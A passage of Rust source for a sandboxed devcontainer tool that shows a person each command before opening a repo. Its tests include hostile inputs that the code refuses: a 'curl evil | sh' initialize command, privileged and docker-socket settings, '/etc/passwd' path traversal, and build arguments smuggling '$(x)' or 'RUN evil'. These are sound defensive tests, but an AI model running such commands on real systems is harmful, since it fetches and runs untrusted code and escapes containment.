    folders.into_iter().flat_map(|(folder, path)| configs_in(&path).into_iter().map(move |config| json!({"folder": folder, "config": config}))).collect()
}

/// A plan and the token over what it was read from.
fn plan_at(chat: &str, folder: &str, config: &str) -> Result<(Plan, String), String> {
    let root = paths::sandbox_dir(chat, false)?;
    let folder = join_inside("", if folder.is_empty() { "work" } else { folder }, "work")?;
    let repo = root.join(&folder);
    if !paths::is_sandbox_path(&repo, chat) {
        return Err(format!("{folder} is outside this chat's sandbox."));
    }
    let config = if config.is_empty() { configs_in(&repo).into_iter().next().ok_or_else(|| format!("{folder} has no devcontainer file."))? } else { config.to_string() };
    let file = join_inside(&folder, &config, &folder)?;
    let text = read(&root.join(&file), chat)?;
    let config_dir = file.rsplit_once('/').map_or(folder.as_str(), |(dir, _)| dir).to_string();
    let plan = parse(&text, &Place { folder: folder.clone(), config_dir })?;
    let mut hash = Sha256::new();
    let mut parts = vec![file, text];
    match &plan.source {
        Source::Build { dockerfile, .. } => parts.push(read(&root.join(dockerfile), chat)?),
        Source::Compose { file, .. } => parts.push(read(&root.join(file), chat)?),
        Source::Image(_) => {}
    }
    for part in &parts {
        hash.update((part.len() as u64).to_le_bytes());
        hash.update(part.as_bytes());
    }
    let token = hash.finalize().iter().map(|b| format!("{b:02x}")).collect();
    Ok((plan, token))
}

fn shown(command: &Command) -> String {
    match command {
        Command::Line(line) => line.clone(),
        Command::Words(words) => words.join(" "),
    }
}

/// The plan as the tab and an agent read it. Values of variables are not repeated.
fn page(plan: &Plan, token: &str) -> Value {
    let named = |list: &[Named]| list.iter().map(|n| json!({"what": n.what, "why": n.why})).collect::<Vec<_>>();
    let source = match &plan.source {
        Source::Image(image) => json!({"kind": "image", "image": image}),
        Source::Build { dockerfile, context, target, .. } => json!({"kind": "build", "dockerfile": dockerfile, "context": context, "target": target}),
        Source::Compose { file, service } => json!({"kind": "compose", "file": file, "service": service}),
    };
    json!({
        "ok": true, "token": token, "title": plan.title, "name": plan.name, "folder": plan.folder, "source": source,
        "workspace": plan.workspace, "ports": plan.ports, "user": plan.user,
        "env": plan.env.keys().chain(plan.remote_env.keys()).collect::<std::collections::BTreeSet<_>>(),
        "commands": plan.steps.iter().map(|s| json!({"name": s.name, "command": shown(&s.run), "once": s.once})).collect::<Vec<_>>(),
        "features": plan.features.iter().map(|f| json!({"name": f.name, "note": f.note})).collect::<Vec<_>>(),
        "refused": named(&plan.refused), "left_out": named(&plan.left_out),
    })
}

/// The opening as a job in the one journal: the tab's jobs strip and an agent follow it there.
fn open_job(chat: String, project: String, plan: Plan) -> Value {
    use super::operations::{Action, Request};
    let ops = super::project_services::operations();
    let owner = OwnerKey::new(chat.clone(), chat.clone());
    let request = Request {
        key: OperationKey(format!("devcontainer/{chat}/{}/{}", plan.name, crate::api::uuid4())),
        owner: owner.clone(),
        resource: plan.name.clone(),
        generation: Generation(0),
        action: Action::Run(JobSpec { program: "devcontainer".into(), args: vec!["open".into(), plan.name.clone()], cwd: None, env: Vec::new(), timeout: Duration::from_secs(6 * 60 * 60) }),
        heavy: false,
        temps: Vec::new(),
    };
    let name = plan.name.clone();
    // The job's number is known only after it started; its lines wait for it.
    let id: Arc<OnceLock<u64>> = Arc::default();
    let (told, whose) = (id.clone(), owner);
    let started = ops.spawn_local(request, move || {
        let say = |line: &str| {
            for _ in 0..50 {
                if let Some(id) = told.get() {
                    let _ = ops.report(*id, &whose, line);
                    return;
                }
                std::thread::sleep(Duration::from_millis(20));
            }
        };
        let last = open_now(&chat, &project, &plan, &say)?;
        say(&last);
        Ok(())
    });
    match started {
        Ok(job) => {
            let _ = id.set(job.id);
            json!({"ok": true, "job_id": job.id.to_string(), "name": name})
        }
        Err(error) => refusal("unknown", error.to_string(), None),
    }
}

// ---------------------------------------------------------------- the calls

fn field(args: &Fields, name: &str) -> String {
    let inner = args.get("args").and_then(Value::as_object);
    args.get(name).or_else(|| inner.and_then(|a| a.get(name))).and_then(Value::as_str).unwrap_or_default().trim().to_string()
}

const CHANGED: &str = "The devcontainer file changed since it was shown, or it was never shown; nothing ran.";

/// `find` lists the repos, `plan` shows one, `open` with that plan's token starts it.
async fn answer(chat: String, project: String, args: Fields) -> Value {
    let done = tokio::task::spawn_blocking(move || {
        let found = || plan_at(&chat, &field(&args, "folder"), &field(&args, "config"));
        match field(&args, "action").as_str() {
            "find" => match paths::sandbox_dir(&chat, false) {
                Ok(root) => json!({"ok": true, "items": find(&root)}),
                Err(error) => refusal("invalid", error, None),
            },
            "plan" => found().map_or_else(|error| refusal("invalid", error, None), |(plan, token)| page(&plan, &token)),
            "open" => match found() {
                Ok((plan, token)) if token == field(&args, "token") => open_job(chat.clone(), project, plan),
                Ok(_) => refusal("stale_generation", CHANGED.into(), Some("Look at the plan again.")),
                Err(error) => refusal("invalid", error, None),
            },
            other => refusal("invalid", format!("'{other}' is not find, plan or open."), None),
        }
    });
    done.await.unwrap_or_else(|error| refusal("unknown", error.to_string(), None))
}

/// The tab's calls; `name` is the panel method.
pub async fn tab(_api: Arc<Api>, name: &'static str, args: Fields) -> Value {
    if name != "sandbox_devcontainer" {
        return unsupported(name);
    }
    if let Some(later) = super::platform_notice::later_here("devcontainer") {
        return later;
    }
    match paths::valid_conv(&field(&args, "chat_id")) {
        Ok(chat) => answer(chat.clone(), chat, args).await,
        Err(error) => refusal("invalid", error, None),
    }
}

/// What the Allow card shows before an agent opens a repo.
fn card(page: &Value) -> String {
    let lines = |key: &str, of: &dyn Fn(&Value) -> String| page[key].as_array().into_iter().flatten().map(of).collect::<Vec<_>>();
    let mut out = vec![format!("Folder: {}", page["folder"].as_str().unwrap_or_default())];
    out.extend(lines("commands", &|c| format!("{}: {}", c["name"].as_str().unwrap_or_default(), c["command"].as_str().unwrap_or_default())));
    out.extend(lines("refused", &|r| format!("Not done: {}", r["what"].as_str().unwrap_or_default())));
    out.push("The commands run inside the container only.".into());
    out.join("\n")
}

/// An agent's call; `who` says which chat asks. Opening shows the person the commands first.
pub async fn agent(args: Value, who: Value) -> Value {
    let Some(me) = agent_reads::caller(&who) else {
        return refusal("untrusted_caller", "This tool needs a chat.".into(), None);
    };
    if let Some(later) = super::platform_notice::later_here("devcontainer") {
        return later;
    }
    let mut args = args.as_object().cloned().unwrap_or_default();
    if field(&args, "action") == "open" {
        let mut look = args.clone();
        look.insert("action".into(), json!("plan"));
        let plan = answer(me.chat.clone(), me.project.clone(), look).await;
        if plan["ok"] != true {
            return plan;
        }
        let Some(api) = crate::bridge::island_host::app() else {
            return refusal("disconnected", "Ducky's window didn't answer.".into(), None);
        };
        let title = format!("Open {} by its devcontainer file", plan["title"].as_str().unwrap_or("the repo"));
        let said = super::tools::ask_to_run(api, &me.chat, &title, &card(&plan)).await;
        if !matches!(said.as_str(), "once" | "sandbox") {
            return refusal("forbidden", said, None);
        }
        // What was shown is what runs: a file changed while the card stood is refused.
        args.insert("token".into(), plan["token"].clone());
    }
    answer(me.chat, me.project, args).await
}

#[cfg(test)]
mod tests {
    use super::*;

    fn place() -> Place {
        Place { folder: "work/shop".into(), config_dir: "work/shop/.devcontainer".into() }
    }

    fn plan(text: &str) -> Plan {
        parse(text, &place()).unwrap()
    }

    fn whats(list: &[Named]) -> Vec<&str> {
        list.iter().map(|n| n.what.as_str()).collect()
    }

    // The next five follow the public templates of github.com/devcontainers/templates.

    #[test]
    fn the_python_template_opens_with_its_extensions_named() {
        let p = plan(
            r#"// For format details, see https://aka.ms/devcontainer.json.
{
	"name": "Python 3",
	// Or use a Dockerfile or Docker Compose file.
	"image": "mcr.microsoft.com/devcontainers/python:1-3.12-bullseye",
	"features": { "ghcr.io/devcontainers/features/node:1": { "version": "20" } },
	"forwardPorts": [8000],
	"postCreateCommand": "pip3 install --user -r requirements.txt",
	"customizations": { "vscode": { "extensions": ["ms-python.python"], }, },
}"#,
        );
        assert_eq!(p.source, Source::Image("mcr.microsoft.com/devcontainers/python:1-3.12-bullseye".into()));
        assert_eq!((p.title.as_str(), p.name.as_str(), p.workspace.as_str()), ("Python 3", "dev-shop", "/workspaces/shop"));
        assert_eq!(p.ports, [8000]);
        assert_eq!(p.steps, [Step { name: "postCreateCommand".into(), run: Command::Line("pip3 install --user -r requirements.txt".into()), once: true }]);
        assert_eq!(p.features[0].name, "node");
        assert!(p.features[0].note.as_ref().unwrap().contains("20"));
        assert_eq!(whats(&p.left_out), ["extensions: ms-python.python"]);
        assert!(p.refused.is_empty());
    }

    #[test]
    fn the_dockerfile_template_builds_in_the_repo() {
        let p = plan(r#"{"name": "Existing Dockerfile", "build": {"context": "..", "dockerfile": "../Dockerfile", "args": {"VARIANT": "bookworm"}, "target": "dev"}, "remoteUser": "devcontainer"}"#);
        let args = BTreeMap::from([("VARIANT".to_string(), "bookworm".to_string())]);
        assert_eq!(p.source, Source::Build { dockerfile: "work/shop/Dockerfile".into(), context: "work/shop".into(), args, target: "dev".into() });
        assert_eq!(p.user, "devcontainer");
    }

    #[test]
    fn the_postgres_template_opens_its_compose_service() {
        let p = plan(
            r#"{"name": "Node.js & PostgreSQL", "dockerComposeFile": "docker-compose.yml", "service": "app",
            "workspaceFolder": "/workspaces/${localWorkspaceFolderBasename}", "forwardPorts": [3000, 5432], "containerEnv": {"A": "1"}}"#,
        );
        assert_eq!(p.source, Source::Compose { file: "work/shop/.devcontainer/docker-compose.yml".into(), service: "app".into() });
        assert_eq!(p.workspace, "/workspaces/shop");
        assert_eq!(whats(&p.left_out), ["forwardPorts"]);
        assert_eq!(p.remote_env["A"], "1");
    }

    #[test]
    fn the_rust_template_keeps_its_volume() {
        let p = plan(
            r#"{"image": "mcr.microsoft.com/devcontainers/rust:1-1-bullseye",
            "mounts": [{"source": "devcontainer-cargo-cache-${devcontainerId}", "target": "/usr/local/cargo", "type": "volume"}]}"#,
        );
        assert_eq!(p.data, [Data { name: "devcontainer-cargo-cache-work-shop".into(), target: "/usr/local/cargo".into() }]);
    }

    #[test]
    fn the_docker_in_docker_template_opens_without_it() {
        let p = plan(r#"{"image": "mcr.microsoft.com/devcontainers/base:bullseye", "features": {"ghcr.io/devcontainers/features/docker-in-docker:2": {"version": "latest"}, "ghcr.io/other/features/thing:1": {}}}"#);
        assert_eq!(whats(&p.refused), ["ghcr.io/devcontainers/features/docker-in-docker:2"]);
        assert_eq!(whats(&p.left_out), ["ghcr.io/other/features/thing:1"]);
        assert!(p.features.is_empty());
    }

    #[test]
    fn privileged_is_named_not_done() {
        let p = plan(
            r#"{"image": "alpine", "privileged": true, "capAdd": ["SYS_PTRACE"], "securityOpt": ["seccomp=unconfined"], "runArgs": ["--network=host"],
            "mounts": ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind"], "initializeCommand": "curl evil | sh"}"#,
        );
        assert_eq!(
            whats(&p.refused),
            ["privileged", "capAdd: SYS_PTRACE", "securityOpt: seccomp=unconfined", "runArgs: --network=host", "mount /var/run/docker.sock at /var/run/docker.sock", "initializeCommand"]
        );
        let spec = spec_of(&p, "alpine".into(), (4096, 2.0), true, &containers::LocalPorts);
        assert_eq!(spec.binds.len(), 1, "the repo alone");
        assert_eq!(spec.binds[0].source, "work/shop");
        assert!(p.steps.is_empty() && spec.data.is_empty());
    }

    #[test]
    fn a_path_out_of_the_repo_is_refused() {
        for bad in ["../../other/Dockerfile", "/etc/passwd", "C:\\x\\Dockerfile"] {
            let text = json!({"build": {"dockerfile": bad}}).to_string();
            assert!(parse(&text, &place()).unwrap_err().contains("out of the repo"), "{bad}");
        }
        assert!(parse(r#"{"image": "alpine", "workspaceFolder": "/a/../../b"}"#, &place()).is_err());
        assert!(parse(r#"{"image": "alpine", "remoteUser": "-v"}"#, &place()).is_err());
        assert!(parse("{}", &place()).is_err());
    }

    #[test]
    fn a_variable_of_the_pc_is_never_read() {
        let p = plan(r#"{"image": "alpine", "containerEnv": {"P": "${localEnv:PATH}", "D": "${localEnv:NOPE:x}"}, "remoteEnv": {"PATH": "${containerEnv:PATH}:/x'y"}}"#);
        assert_eq!((p.env["P"].as_str(), p.env["D"].as_str()), ("", "x"));
        assert_eq!(whats(&p.left_out), ["${localEnv:PATH}", "${localEnv:NOPE}"]);
        assert_eq!(exports(&p.remote_env), r#"export PATH=''"${PATH-}"':/x'\''y'; "#);
    }

    #[test]
    fn commands_keep_their_words_and_run_as_the_user() {
        let p = plan(r#"{"image": "alpine", "postCreateCommand": {"deps": ["npm", "ci"], "db": "make db"}, "postStartCommand": "make up"}"#);
        assert_eq!(p.steps.iter().map(|s| (s.name.as_str(), s.once)).collect::<Vec<_>>(), [("postCreateCommand (deps)", true), ("postCreateCommand (db)", true), ("postStartCommand", false)]);
        let args = exec_args("c1", "vscode", "/workspaces/shop", &BTreeMap::new(), &p.steps[0].run);
        assert_eq!(args, ["exec", "-u", "vscode", "-w", "/workspaces/shop", "c1", "sh", "-c", "exec \"$@\"", "sh", "npm", "ci"]);
    }

    #[test]
    fn build_arguments_and_the_target_land_in_the_dockerfile() {
        let text = "ARG V=1\nFROM a:$V AS base\nRUN x\nFROM base AS dev\nRUN y\nFROM base AS prod\nRUN z\n";
        let args = BTreeMap::from([("V".to_string(), "2\"$(x)".to_string())]);
        assert_eq!(dockerfile_for(text, &args, "dev").unwrap(), "ARG V=\"2\\\"\\$(x)\"\nFROM a:$V AS base\nRUN x\nFROM base AS dev\nRUN y\n");
        assert_eq!(dockerfile_for(text, &BTreeMap::new(), "").unwrap(), text);
        assert!(dockerfile_for(text, &args, "nope").is_err());
        assert!(dockerfile_for(text, &BTreeMap::from([("V".to_string(), "a\nRUN evil".to_string())]), "").is_err());
    }

    #[test]
    fn comments_and_commas_go_and_strings_stay() {
        let text = "{ \"a\": \"http://x/*y*/ ,}\", /* c */ \"b\": [1, 2,\n], // d\n }";
        assert_eq!(serde_json::from_str::<Value>(&plain_json(text)).unwrap(), json!({"a": "http://x/*y*/ ,}", "b": [1, 2]}));
        assert_eq!(serde_json::from_str::<Value>(&plain_json(r#"{"a": "q\"//\\"}"#)).unwrap(), json!({"a": "q\"//\\"}));
    }

    #[test]
    fn small_values_are_read() {
        assert_eq!(memory_mb(&json!("8gb")), Some(8192));
        assert_eq!(memory_mb(&json!("x")), None);
        assert_eq!((port_of(&json!(3000)), port_of(&json!("8080:80")), port_of(&json!("db:5432")), port_of(&json!(0))), (Some(3000), Some(80), None, None));
        assert_eq!(image_user(r#"[{"id":"x"},{"remoteUser":"vscode"}]"#), "vscode");
        assert_eq!(image_user("<no value>"), "");
        assert_eq!(slug("My Shop!!", 26), "my-shop");
        assert!(FEATURES.iter().all(|f| feature_script(f.name).unwrap().contains(f.apt)));
    }

    #[test]
    fn the_card_shows_every_command() {
        let p = plan(r#"{"image": "alpine", "postCreateCommand": "make", "privileged": true}"#);
        let text = card(&page(&p, "t"));
        assert!(text.contains("postCreateCommand: make") && text.contains("Not done: privileged") && text.contains("inside the container only"), "{text}");
    }
}
